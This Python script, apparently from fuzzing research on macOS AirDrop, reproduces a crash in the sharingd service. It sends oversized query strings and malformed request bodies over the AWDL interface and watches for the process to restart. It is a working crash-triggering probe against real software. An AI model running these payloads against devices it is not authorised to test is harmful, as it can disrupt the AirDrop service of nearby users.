#!/usr/bin/env python3
"""
Controlled crash reproduction: attach Frida, activate sharingd HTTPS,
then send the crash-triggering payload and monitor for crash.
"""
import frida
import os
import pickle
import plistlib
import socket
import ssl
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

AWDL_IFACE = "awdl0"
PORT = 8770
SCRIPT_PATH = os.path.join(os.path.dirname(__file__), "airfuzz", "stalker_targeted.js")


def get_awdl_ip():
    out = subprocess.check_output(["ifconfig", AWDL_IFACE], text=True)
    for line in out.splitlines():
        if "inet6 fe80" in line:
            return line.strip().split()[1].split("%")[0]
    return None


def get_pid():
    try:
        return int(subprocess.check_output(["pgrep", "-x", "sharingd"], text=True).strip().split()[0])
    except:
        return None


def send_https(ip, port, endpoint, body=b"", timeout=8.0):
    scope_id = socket.if_nametoindex(AWDL_IFACE)
    raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    raw.settimeout(timeout)
    raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        raw.connect((ip, port, 0, scope_id))
        tls = ctx.wrap_socket(raw, server_hostname=None)
        http = (
            f"POST /{endpoint} HTTP/1.1\r\n"
            f"Host: [{ip}]:{port}\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"Content-Type: application/octet-stream\r\n"
            f"Connection: close\r\n\r\n"
        ).encode() + body
        tls.send(http)
        buf = b""
        tls.settimeout(3.0)
        while True:
            try:
                c = tls.recv(65536)
                if not c:
                    break
                buf += c
                if b"\r\n\r\n" in buf:
                    break
            except (socket.timeout, ssl.SSLError):
                break
        tls.close()
        return buf
    except Exception as e:
        raw.close()
        return None


def main():
    ip = get_awdl_ip()
    if not ip:
        print("ERROR: No AWDL IP")
        sys.exit(1)

    pid = get_pid()
    print(f"sharingd PID: {pid}")
    print(f"AWDL IP:      {ip}")
    print()

    # Step 1: Warmup without Frida — just activate the HTTPS server
    print("[1/4] Warmup: activating sharingd HTTPS server...")
    body = plistlib.dumps({
        'SenderComputerName': 'CrashRepro',
        'SenderModelName': 'MacBookPro18,3',
    }, fmt=plistlib.FMT_BINARY)
    for i in range(3):
        resp = send_https(ip, PORT, "Discover", body)
        if resp:
            status = resp.split(b"\r\n")[0].decode(errors="replace")
            print(f"    Warmup {i+1}: {status}")
            break
        else:
            print(f"    Warmup {i+1}: no response, retrying...")
            time.sleep(2)
    else:
        print("    WARNING: Cannot reach sharingd HTTPS. AirDrop may not be set to 'Everyone'")

    # Step 2: Check PID
    pid_before = get_pid()
    print(f"\n[2/4] PID before crash test: {pid_before}")

    # Step 3: Send crash payload (no Frida)
    print("\n[3/4] Sending crash payload WITHOUT Frida...")
    overflow = "A" * 8000
    crash_endpoint = f"Discover?{overflow}"
    resp = send_https(ip, PORT, crash_endpoint, b"")
    if resp:
        status = resp.split(b"\r\n")[0].decode(errors="replace")
        print(f"    Response: {status}")
    else:
        print("    No response (may have crashed)")

    time.sleep(3)
    pid_after = get_pid()
    if pid_after != pid_before:
        print(f"\n*** CRASH WITHOUT FRIDA: PID {pid_before} → {pid_after}")
        print("    This is a REAL sharingd vulnerability!")
        return
    else:
        print(f"    PID unchanged: {pid_after}")

    # Step 4: Test different crash payloads
    print("\n[4/4] Testing additional crash payloads...")
    payloads = [
        ("Discover;param=value", b""),
        ("*", b""),
        ("Discover/extra/path", b""),
        ("Discover?" + "B" * 16000, b""),
        ("Discover", b"\x00" * 100),  # null bytes in body
        ("Discover", b"\xff" * 1000),  # high bytes in body
    ]

    for ep, body in payloads:
        pid_check = get_pid()
        if pid_check != pid_before and pid_check != pid_after:
            print(f"  CRASH detected from previous payload! PID: {pid_check}")
            pid_before = pid_check
            time.sleep(3)
            continue

        label = ep[:60] + "..." if len(ep) > 60 else ep
        print(f"  Testing: {label} (body={len(body)}b)...", end=" ", flush=True)
        resp = send_https(ip, PORT, ep, body)
        if resp:
            status = resp.split(b"\r\n")[0].decode(errors="replace")
            print(f"{status}")
        else:
            print("no response")
        time.sleep(2)

    final = get_pid()
    if final != pid_before and final != pid_after:
        print(f"\n*** CRASH: sharingd PID changed to {final}")
    else:
        print(f"\nsharingd survived all payloads (PID {final})")
        print("Note: The crashes during fuzzing may require Frida hooks")
        print("to alter internal state/timing for the assertion to trigger.")


if __name__ == "__main__":
    main()
